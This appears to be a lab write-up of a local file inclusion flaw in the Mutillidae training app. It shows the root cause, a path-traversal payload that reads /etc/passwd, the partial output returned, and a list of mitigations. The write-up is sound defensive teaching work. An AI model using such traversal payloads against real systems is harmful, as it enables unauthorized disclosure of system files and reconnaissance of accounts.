# Local File Inclusion (LFI) Analysis

**Analyst:** Yash Patel (`APSPL2652401`)  
**Target:** Mutillidae File Inclusion Module (`192.168.56.4`)  

---

## 1. Objective

Analyze path-traversal vulnerabilities in dynamic file-loading parameters and document strict allowlist controls to prevent unauthorized local file disclosure.

---

## 2. Vulnerability & Proof of Concept

### Root Cause
The application passed a URL query parameter (`page=` / `file=`) directly into a server-side file include function without path normalization or allowlist validation.

### Traversal Payload
```text
index.php?page=include.php&file=../../../../etc/passwd
```

### Observed Output (Partial `/etc/passwd`)
```text
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/bin/nologin
sys:x:3:3:sys:/dev:/usr/bin/nologin
...
msfadmin:x:1000:1000:msfadmin:/home/msfadmin:/bin/bash
```

Exposure of arbitrary system files enables reconnaissance of local user accounts, configuration files, and application source code.

---

## 3. Mitigation & Secure Coding

1. **Strict Allowlisting (Primary Defense):** Map user-selectable identifiers (`id=1` -> `about.php`) against an explicit server-side allowlist rather than accepting file paths.
2. **Disable Remote Inclusion:** Set `allow_url_include = Off` and `allow_url_fopen = Off` in PHP configuration where unused to block RFI.
3. **Path Canonicalization & Filtering:** Resolve paths with `realpath()` and verify they reside strictly inside the intended base directory before reading.